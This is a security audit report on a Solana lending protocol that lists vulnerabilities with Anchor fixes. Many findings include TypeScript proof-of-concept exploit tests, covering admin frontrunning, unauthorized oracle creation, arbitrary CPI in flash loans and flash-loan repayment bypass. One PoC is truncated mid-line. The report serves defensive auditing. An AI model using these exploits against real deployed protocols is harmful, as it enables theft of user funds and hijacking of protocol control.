# Security Report

## Initialize Protocol - Admin Frontrunning Attack

**Severity**: Medium

**Location**: `protocol.rs:17`

**Description**: Once the program has been deployed anyone can become the protocol admin by calling the initialize_protocol instruction

**Impact**: Attacker gains admin privileges over entire protocol

**Proof of Concept**:

```typescript
it("EXPLOIT: Initialize Protocol - Admin Frontrunning Attack", async () => {
  await program.methods
    .initializeProtocol()
    .accounts({
      protocolState,
      admin: user1.publicKey,
      systemProgram: SystemProgram.programId,
    })
    .signers([user1])
    .rpc();

  const protocolStateAccount = await program.account.protocolState.fetch(
    protocolState
  );
  expect(protocolStateAccount.admin.toString()).to.equal(
    user1.publicKey.toString()
  );
  expect(protocolStateAccount.totalMarkets.toNumber()).to.equal(0);
  expect(protocolStateAccount.isPaused).to.equal(false);
});
```

**Recommendation**: Add an address constraint so only a specific pubkey can initialize the protocol

**Fix**:

```rust
    #[account(
        mut,
        address = pubkey!("MetaLendAdmin111111111111111111111111111111")
    )]
    pub admin: Signer<'info>,
```

---

## Initialize Protocol - Unused state

**Severity**: Low

**Location**: `state.rs:4-10`

**Description**: The ProtocolState has keys that are not being used. The total_markets is only ever set but not read and the is_paused is set on initialization and never read.

**Impact**: Larger rent exemption required to store account and could give false sense of confidence to developers that functionality exists when it does not e.g. being able to pause the protocol when necessary

**Proof of Concept**:

```typescript
it("EXPLOIT: Initialize Protocol - Unused state", async () => {
  await program.methods
    .initializeProtocol()
    .accounts({
      protocolState,
      admin: admin.publicKey,
      systemProgram: SystemProgram.programId,
    })
    .signers([admin])
    .rpc();

  const protocolStateAccount = await program.account.protocolState.fetch(
    protocolState
  );
  expect(protocolStateAccount.admin.toString()).to.equal(
    admin.publicKey.toString()
  );
  expect(protocolStateAccount.totalMarkets.toNumber()).to.equal(0);
  expect(protocolStateAccount.isPaused).to.equal(false);
});
```

**Recommendation**: Only store what is necessary in account state or implement functionality to use state such as is_paused functionality

**Fix**:

```
/// Global protocol configuration and admin controls
#[account]
pub struct ProtocolState {
    pub admin: Pubkey,
    pub bump: u8,
}
```

---

## Create Oracle - Missing Authorization Check

**Severity**: Critical

**Location**: `contexts.rs:303-319

**Description**: There is no authority check on the create oracle instruction

**Impact**: Any keypair can create an oracle for any mint and therefore update the price of that mint

**Proof of Concept**:

```typescript
it("EXPLOIT: Create Oracle - Missing Authorization Check", async () => {
  const sourceData = Buffer.from("mock_pyth_source_data");
  const usdtMint = await createMint(
    provider.connection,
    admin,
    admin.publicKey,
    admin.publicKey,
    6
  );
  const exploitOracle = PublicKey.findProgramAddressSync(
    [Buffer.from("oracle"), usdtMint.toBuffer()],
    program.programId
  )[0];

  await program.methods
    .createOracle(sourceData, new anchor.BN(1_000_000), 6)
    .accounts({
      oracle: exploitOracle,
      mint: usdtMint,
      authority: user1.publicKey,
      systemProgram: SystemProgram.programId,
    })
    .signers([user1])
    .rpc();

  const oracleAccount = await program.account.oracle.fetch(exploitOracle);
  expect(oracleAccount.mint.toString()).to.equal(usdtMint.toString());
  expect(oracleAccount.authority.toString()).to.equal(
    user1.publicKey.toString()
  );
});
```

**Recommendation**: Create oracle should be limited to protocol admins

**Fix**:

```rust
#[account(
   seeds = [b"protocol"],
   bump = protocol_state.bump,
   has_one = admin
)]
pub protocol_state: Account<'info, ProtocolState>,

pub admin: Signer<'info>,
```

---

## Create Oracle - Missing Input Validation

**Severity**: Critical

**Location**: `contexts.rs:48`, `contexts.rs:157`

**Description**: There is no input validation on the create oracle instruction

**Impact**: Any input can be passed to this instruction such as very large source data, a zero initial price or a mint with 255 decimals

**Proof of Concept**:

```typescript
it("EXPLOIT: Create Oracle - Missing Input Validation", async () => {
  const sourceData = Buffer.from("mock_pyth_source_data");
  const exploitMint = await createMint(
    provider.connection,
    admin,
    admin.publicKey,
    admin.publicKey,
    6
  );
  const exploitOracle = PublicKey.findProgramAddressSync(
    [Buffer.from("oracle"), exploitMint.toBuffer()],
    program.programId
  )[0];

  await program.methods
    .createOracle(sourceData, new anchor.BN(0), 255)
    .accounts({
      oracle: exploitOracle,
      mint: exploitMint,
      authority: admin.publicKey,
      systemProgram: SystemProgram.programId,
    })
    .signers([admin])
    .rpc();

  const oracleAccount = await program.account.oracle.fetch(exploitOracle);
  expect(oracleAccount.mint.toString()).to.equal(exploitMint.toString());
  expect(oracleAccount.price.toNumber()).to.equal(0);
});
```

**Recommendation**: Set lower and upper bounds for source, initial price, and decimals

**Fix**:

```rust
require!(initial_price > 0, "Price must be greater than zero");
require!(decimals <= 12, "Decimals cannot exceed 12");
require!(source.len() <= 100, "Source data too large");
```

---

## Create Market - Missing Input Validation

**Severity**: High

**Location**: `market.rs:23-24`

**Description**: There is no input validation in the parameters of this instruction

**Impact**: You can create situations that allow for over collateralized borrowing, impossible liquidation conditions, or markets not functional

**Proof of Concept**:

```typescript
it("EXPLOIT: Create Market - Missing Input Validation", async () => {
  const [market2] = PublicKey.findProgramAddressSync(
    [
      Buffer.from("market"),
      new anchor.BN(2).toArrayLike(Buffer, "le", 8),
      usdcMint.toBuffer(),
      ethMint.toBuffer(),
    ],
    program.programId
  );

  const [supplyVault2] = PublicKey.findProgramAddressSync(
    [
      Buffer.from("supply_vault"),
      new anchor.BN(2).toArrayLike(Buffer, "le", 8),
      usdcMint.toBuffer(),
    ],
    program.programId
  );

  const [collateralVault2] = PublicKey.findProgramAddressSync(
    [
      Buffer.from("collateral_vault"),
      new anchor.BN(2).toArrayLike(Buffer, "le", 8),
      ethMint.toBuffer(),
    ],
    program.programId
  );

  await program.methods
    .createMarket(new anchor.BN(2), new anchor.BN(0), new anchor.BN(0))
    .accounts({
      market: market2,
      protocolState,
      supplyMint: usdcMint,
      collateralMint: ethMint,
      supplyOracle: usdcOracle,
      collateralOracle: ethOracle,
      supplyVault: supplyVault2,
      collateralVault: collateralVault2,
      creator: admin.publicKey,
      tokenProgram: TOKEN_PROGRAM_ID,
      systemProgram: SystemProgram.programId,
    })
    .signers([admin])
    .rpc();

  const marketAccount = await program.account.market.fetch(market2);
  expect(marketAccount.supplyMint.toString()).to.equal(usdcMint.toString());
  expect(marketAccount.collateralMint.toString()).to.equal(ethMint.toString());
  expect(marketAccount.marketAdmin.toString()).to.equal(
    admin.publicKey.toString()
  );
  expect(marketAccount.collateralFactor.toNumber()).to.equal(0);
  expect(marketAccount.isActive).to.equal(true);
});
```

**Recommendation**: Set lower and upper bounds for collateral factor and liquidation thresholds

**Fix**:

```rust
require!(collateral_factor > 0 && collateral_factor <= 10000, "Invalid collateral factor");
require!(liquidation_threshold > collateral_factor && liquidation_threshold <= 10000, "Invalid liquidation threshold");
```

---

## Create Market - Missing Oracle Account Validation

**Severity**: Critical

**Location**: `contexts.rs:38-41`

**Description**: Oracle accounts have no validation checks

**Impact**: Malicious market creator could pass fake oracle accounts with manipulated price feeds

**Proof of Concept**:

```typescript
it("EXPLOIT: Create Market - Missing Oracle Account Validation", async () => {
  const exploitMint = await createMint(
    provider.connection,
    admin,
    admin.publicKey,
    admin.publicKey,
    6
  );
  const exploitOracle = PublicKey.findProgramAddressSync(
    [Buffer.from("oracle"), exploitMint.toBuffer()],
    program.programId
  )[0];

  const [exploitMarket] = PublicKey.findProgramAddressSync(
    [
      Buffer.from("market"),
      new anchor.BN(3).toArrayLike(Buffer, "le", 8),
      usdcMint.toBuffer(),
      exploitMint.toBuffer(),
    ],
    program.programId
  );

  const [exploitSupplyVault] = PublicKey.findProgramAddressSync(
    [
      Buffer.from("supply_vault"),
      new anchor.BN(3).toArrayLike(Buffer, "le", 8),
      usdcMint.toBuffer(),
    ],
    program.programId
  );

  const [exploitCollateralVault] = PublicKey.findProgramAddressSync(
    [
      Buffer.from("collateral_vault"),
      new anchor.BN(3).toArrayLike(Buffer, "le", 8),
      exploitMint.toBuffer(),
    ],
    program.programId
  );

  await program.methods
    .createMarket(new anchor.BN(3), new anchor.BN(8000), new anchor.BN(8500))
    .accounts({
      market: exploitMarket,
      protocolState,
      supplyMint: usdcMint,
      collateralMint: exploitMint,
      supplyOracle: usdcOracle,
      collateralOracle: exploitOracle,
      supplyVault: exploitSupplyVault,
      collateralVault: exploitCollateralVault,
      creator: admin.publicKey,
      tokenProgram: TOKEN_PROGRAM_ID,
      systemProgram: SystemProgram.programId,
    })
    .signers([admin])
    .rpc();

  const marketAccount = await program.account.market.fetch(exploitMarket);
  expect(marketAccount.supplyMint.toString()).to.equal(usdcMint.toString());
  expect(marketAccount.collateralMint.toString()).to.equal(
    exploitMint.toString()
  );
  expect(marketAccount.marketAdmin.toString()).to.equal(
    admin.publicKey.toString()
  );
  expect(marketAccount.collateralFactor.toNumber()).to.equal(8000);
  expect(marketAccount.isActive).to.equal(true);
});
```

**Recommendation**: Oracle accounts should have account checks and a constraint to ensure the oracle mint is correct

**Fix**:

```rust
#[account(
    constraint = supply_oracle.mint == supply_mint.key()
)]
pub supply_oracle: Account<'info, Oracle>,

#[account(
    constraint = collateral_oracle.mint == collateral_mint.key()
)]
pub collateral_oracle: Account<'info, Oracle>,
```

---

## Create Market - Duplicate Accounts

**Severity**: Medium

**Location**: `market.rs:16-17`

**Description**: There is no check preventing the supply_mint and collateral_mint being the same token account

**Impact**: Users can create markets where the same asset is being lent and borrowed

**Proof of Concept**:

```typescript
it("EXPLOIUT: Create Market - Duplicate Accounts", async () => {
  const exploitMint = await createMint(
    provider.connection,
    admin,
    admin.publicKey,
    admin.publicKey,
    6
  );
  const exploitOracle = PublicKey.findProgramAddressSync(
    [Buffer.from("oracle"), exploitMint.toBuffer()],
    program.programId
  )[0];

  const [exploitMarket] = PublicKey.findProgramAddressSync(
    [
      Buffer.from("market"),
      new anchor.BN(4).toArrayLike(Buffer, "le", 8),
      exploitMint.toBuffer(),
      exploitMint.toBuffer(),
    ],
    program.programId
  );

  const [exploitSupplyVault] = PublicKey.findProgramAddressSync(
    [
      Buffer.from("supply_vault"),
      new anchor.BN(4).toArrayLike(Buffer, "le", 8),
      exploitMint.toBuffer(),
    ],
    program.programId
  );

  const [exploitCollateralVault] = PublicKey.findProgramAddressSync(
    [
      Buffer.from("collateral_vault"),
      new anchor.BN(4).toArrayLike(Buffer, "le", 8),
      exploitMint.toBuffer(),
    ],
    program.programId
  );

  await program.methods
    .createMarket(new anchor.BN(4), new anchor.BN(8000), new anchor.BN(8500))
    .accounts({
      market: exploitMarket,
      protocolState,
      supplyMint: exploitMint,
      collateralMint: exploitMint,
      supplyOracle: usdcOracle,
      collateralOracle: exploitOracle,
      supplyVault: exploitSupplyVault,
      collateralVault: exploitCollateralVault,
      creator: admin.publicKey,
      tokenProgram: TOKEN_PROGRAM_ID,
      systemProgram: SystemProgram.programId,
    })
    .signers([admin])
    .rpc();

  const marketAccount = await program.account.market.fetch(exploitMarket);
  expect(marketAccount.supplyMint.toString()).to.equal(exploitMint.toString());
  expect(marketAccount.collateralMint.toString()).to.equal(
    exploitMint.toString()
  );
  expect(marketAccount.marketAdmin.toString()).to.equal(
    admin.publicKey.toString()
  );
  expect(marketAccount.collateralFactor.toNumber()).to.equal(8000);
  expect(marketAccount.isActive).to.equal(true);
});
```

**Recommendation**: Add a check to confirm the supply_mint and collateral_mint are different token accounts

**Fix**:

```rust
 require!(ctx.accounts.supply_mint.key() != ctx.accounts.collateral_mint.key(), "Supply and collateral mints must be different");
```

---

## Initialize User Deposit - Raw Account Creation

**Severity**: Medium

**Location**: `user_deposit.rs:11`

**Description**: The instruction is relying on raw account creation instead of leveraging Anchor

**Impact**: All security checks need to be handled yourself (account exists, pda validation, rent excemption, etc) and more likely to have bugs

**Proof of Concept**: N/A

**Recommendation**: Use account struct to init the initialize user deposit account

**Fix**:

```rust
#[account(
	init,
	payer = authority,
	space = UserDeposit::SPACE,
	bump,
	...
)]
```

---

## Initialize User Deposit - Missing Market Active Check

**Severity**: Medium

**Location**: `user_deposit.rs:11`

**Description**: There is no check to determine whether the market is active or not

**Impact**: Accounts are created for inactive markets and store lamports for rent expemption

**Proof of Concept**: No proof of concept as not able to set market active to false

**Recommendation**: Check the market is active before creating an account

**Fix**:

```rust
require!(market.is_active)
```

---

## Borrow - Missing Oracle Account Validation

**Severity**: Critical

**Location**: `contexts.rs:162-165`

**Description**: The borrow instruction is missing account validation for oracles. It does not check the account is derived from PDA seeds and does not check the oracle mint matches the supply or collateral mint

**Impact**: Fake oracle accounts can be parsed to the instruction with mismatched mints and prices

**Proof of Concept**: Would be similar as proof of concept above where oracle validation was missing

**Recommendation**: Add seeds to correctly match the PDA and a constraint to confirm the mint matches the supply and collateral mint

**Fix**:

```rust
#[account(
    constraint = supply_oracle.mint == supply_mint.key()
)]
pub supply_oracle: Account<'info, Oracle>,

#[account(
    constraint = collateral_oracle.mint == collateral_mint.key()
)]
pub collateral_oracle: Account<'info, Oracle>,
```

---

## Update Market Params - Missing Authority Check

**Severity**: Critical

**Location**: `contexts.rs:294-299`

**Description**: There is no authority check on the update market params instruction

**Impact**: Any keypair can update the market params account

**Proof of Concept**:

```typescript
it("EXPLOIT: Update Market Params - Missing Authority Check", async () => {
  await program.methods
    .updateMarketParams(new anchor.BN(5000), new anchor.BN(6000))
    .accounts({
      market: market,
      authority: user1.publicKey,
    })
    .signers([user1])
    .rpc();

  const marketAccount = await program.account.market.fetch(market);
  expect(marketAccount.collateralFactor.toNumber()).to.equal(5000);
  expect(marketAccount.liquidationThreshold.toNumber()).to.equal(6000);
});
```

**Recommendation**: Use the has_one constraint to ensure the signer matches the market_admin value on the market account.

**Fix**:

```rust
#[derive(Accounts)]
pub struct UpdateMarketParams<'info> {
    #[account(
        mut,
        has_one = market_admin,
    )]
    pub market: Account<'info, Market>,
    pub market_admin: Signer<'info>,
}
```

---

## Update Market Params - Missing Input Validation

**Severity**: High

**Location**: `market_admin.rs:10`

**Description**: There is no input validation in the parameters of this instruction

**Impact**: You can create situations that allow for over collateralized borrowing, impossible liquidation conditions, or markets not functional

**Proof of Concept**:

```typescript
it("EXPLOIT: Update Market Params - Missing Input Validation", async () => {
  await program.methods
    .updateMarketParams(new anchor.BN(15000), new anchor.BN(5000))
    .accounts({
      market: market,
      authority: admin.publicKey,
    })
    .signers([admin])
    .rpc();

  const marketAccount = await program.account.market.fetch(market);
  expect(marketAccount.collateralFactor.toNumber()).to.equal(15000);
  expect(marketAccount.liquidationThreshold.toNumber()).to.equal(5000);
});
```

**Recommendation**: Set lower and upper bounds for collateral factor and liquidation thresholds

**Fix**:

```rust
require!(collateral_factor > 0 && collateral_factor <= 10000, "Invalid collateral factor");
require!(liquidation_threshold > collateral_factor && liquidation_threshold <= 10000, "Invalid liquidation threshold");
```

---

## Flash Loan - Arbitrary CPI via Remaining Accounts

**Severity**: Critical

**Location**: `flash_loan.rs:50-70`

**Description**: The flash loan instruction allows users to call arbitrary programs via remaining accounts without any validation

**Impact**: Attackers can call any program on Solana with arbitrary data and can bypass access control or drain funds.

**Proof of Concept**:

```typescript
// NOTE: This is more just an example, as you would have to deploy another program to test this
it("EXPLOIT: Flash Loan - Arbitrary CPI via Remaining Accounts", async () => {
  const flashLoanAmount = 100 * 1e6;

  await program.methods
    .flashLoan(
      new anchor.BN(1),
      new anchor.BN(flashLoanAmount),
      Buffer.from([])
    )
    .accounts({
      market: market,
      supplyVault: supplyVault,
      supplyMint: usdcMint,
      collateralMint: ethMint,
      userSupplyAccount: user1UsdcAccount,
      user: user1.publicKey,
    })
    .remainingAccounts([
      { pubkey: SystemProgram.programId, isWritable: false, isSigner: false },
      { pubkey: admin.publicKey, isWritable: true, isSigner: false },
      { pubkey: user1.publicKey, isWritable: true, isSigner: false },
    ])
    .signers([user1])
    .rpc();
});
```

**Recommendation**: Remaining accounts should be validated such as using a whitelist of programs allowed

**Fix**:

```rust
let allowed_programs = [
    TOKEN_PROGRAM_ID,

];
for account_info in ctx.remaining_accounts {
    if account_info.executable {
        require!(allowed_programs.contains(&account_info.key()), "Program not whitelisted");
    }
}
```

---

## Flash Loan - Missing Input Validation

**Severity**: Medium

**Location**: `flash_loan.rs:14`

**Description**: The flash loan instruction does not run validation on the inputs. For example there is not a check to ensure the amount exceeds the supply vault balance

**Impact**: ...

**Proof of Concept**:

```typescript
// NOTE: The instruction will fail due to insufficient funds, but the point is the lack of input validation
it("EXPLOIT: Flash Loan - Missing Input Validation", async () => {
  const vaultBalance = await getAccount(provider.connection, supplyVault);
  const excessiveAmount = Number(vaultBalance.amount) + 1000000;

  await program.methods
    .flashLoan(
      new anchor.BN(1),
      new anchor.BN(excessiveAmount),
      Buffer.from([])
    )
    .accounts({
      market: market,
      supplyVault: supplyVault,
      supplyMint: usdcMint,
      collateralMint: ethMint,
      userSupplyAccount: user1UsdcAccount,
      user: user1.publicKey,
    })
    .remainingAccounts([
      { pubkey: TOKEN_PROGRAM_ID, isWritable: false, isSigner: false },
      { pubkey: user1UsdcAccount, isWritable: true, isSigner: false },
    ])
    .signers([user1])
    .rpc();
});
```

**Recommendation**: Add validation for all the inputs for the flash loan instruction

**Fix**:

```rust
require!(amount > 0, "Amount must be greater than zero");
require!(amount <= ctx.accounts.supply_vault.amount, "Insufficient vault balance");
```

---

## Flash Loan - Stale Account Data

**Severity**: Critical

**Location**: `flash_loan:72-81`

**Description**: After the CPI callback execution the code checks the final vault balance but does not reload the account data

**Impact**: The verification to ensure the flash loan was repaid can be bypassed

**Proof of Concept**:

```typescript
  // NOTE: This is just an example as you need another program to call back
  it("EXPLOIT: Flash Loan - Stale Account Data", async () => {
    const flashLoanAmount = 50 * 1e6;

    const initialVault = await getAccount(provider.connection, supplyVault);
    const initialBalance = Number(initialVault.amount);

    await program.methods
      .flashLoan(
        new anchor.BN(1),
        new anchor.BN(flashLoanAmount),
        Buffer.from([])
      )
      .accounts({
        market: market,
        supplyVault: supplyVault,
        supplyMint: usdcMint,
        collateralMint: ethMint,
        userSupplyAccount: user1UsdcAccount,
        user: user1.publicKey,
      })
      .remainingAccounts([
        { pubkey: TOKEN_PROGRAM_ID, isWritable: false, isSigner: false },
        { pubkey: supplyVault, isWritable: true, isSigner: false },
        { pubkey: user1UsdcAccount, isWritable: true, isSigner: false },
      ])
      .signers([user1])
      .rpc();

    const finalVault = await getAccount(provider.connection, supplyVault);
    const finalBalance = Number(finalVault.amount);
    expect(fi
```

**Recommendation**: Reload the account data before checking if the flash loan was repaid

**Fix**:

```rust
ctx.accounts.supply_vault.reload()?;
```

---

## Liquidate - One oracle used for supply and collateral

**Severity**: High

**Location**: `liquidate.rs:17-25`

**Description**: The liquidate instruction uses one oracle but the UserDeposit struct says the collateral_deposited is for the collateral_mint and the borrowed_amount is for the supply_mint

**Impact**: The price calculation will be incorrect and might cause positions to be incorrectly liquidated

**Proof of Concept**: N/A

**Recommendation**: Supply the oracle for both the supply oracle and collateral oracle

**Fix**:

```rust
#[account(
    constraint = supply_oracle.mint == supply_mint.key()
)]
pub supply_oracle: Account<'info, Oracle>,

#[account(
    constraint = collateral_oracle.mint == collateral_mint.key()
)]
pub collateral_oracle: Account<'info, Oracle>,
```

---

## Liquidate - Missing Oracle Account Validation

**Severity**: Critical

**Location**: `contexts.rs:229-230`

**Description**: Oracle accounts have no validation checks

**Impact**: Malicious market creator could pass fake oracle accounts with manipulated price feeds

**Proof of Concept**: Would be similar as proof of concept above where oracle validation was missing

**Recommendation**: Oracle accounts should have account checks and a constraint to ensure the oracle mint is correct

**Fix**:

```rust
#[account(
    constraint = supply_oracle.mint == supply_mint.key()
)]
pub supply_oracle: Account<'info, Oracle>,

#[account(
    constraint = collateral_oracle.mint == collateral_mint.key()
)]
pub collateral_oracle: Account<'info, Oracle>,
```

---

## Close User Deposit - Account Validation

**Severity**: High

**Location**: `contexts.rs:280`

**Description**: The user deposit account is not validated using seeds to ensure the signer can close the account

**Impact**: An attacker can close accounts they did not open and reclaim the rent

**Proof of Concept**:

```typescript
// NOTE: This is just an example as you do need to withdraw repay, and withdraw first
it("EXPLOIT: Close User Deposit - Account Validation", async () => {
  await program.methods
    .closeUserDeposit()
    .accounts({
      userDeposit: user1Deposit,
      user: user2.publicKey,
    })
    .signers([user2])
    .rpc();
});
```

**Recommendation**: Add seeds to the user_deposit account

**Fix**:

```rust
#[account(
    mut,
    seeds = [b"user_deposit", user.key().as_ref(), market.key().as_ref()],
    bump
)]
pub user_deposit: Account<'info, UserDeposit>,
```

---

## Withdraw - Missing Oracle Account Validation

**Severity**: Critical

**Location**: `contexts.rs:120-123`

**Description**: Oracle accounts have no validation checks

**Impact**: Malicious market creator could pass fake oracle accounts with manipulated price feeds

**Proof of Concept**: Would be similar as proof of concept above where oracle validation was missing

**Recommendation**: Oracle accounts should have account checks and a constraint to ensure the oracle mint is correct

**Fix**:

```rust
#[account(
    constraint = supply_oracle.mint == supply_mint.key()
)]
pub supply_oracle: Account<'info, Oracle>,

#[account(
    constraint = collateral_oracle.mint == collateral_mint.key()
)]
pub collateral_oracle: Account<'info, Oracle>,
```

---
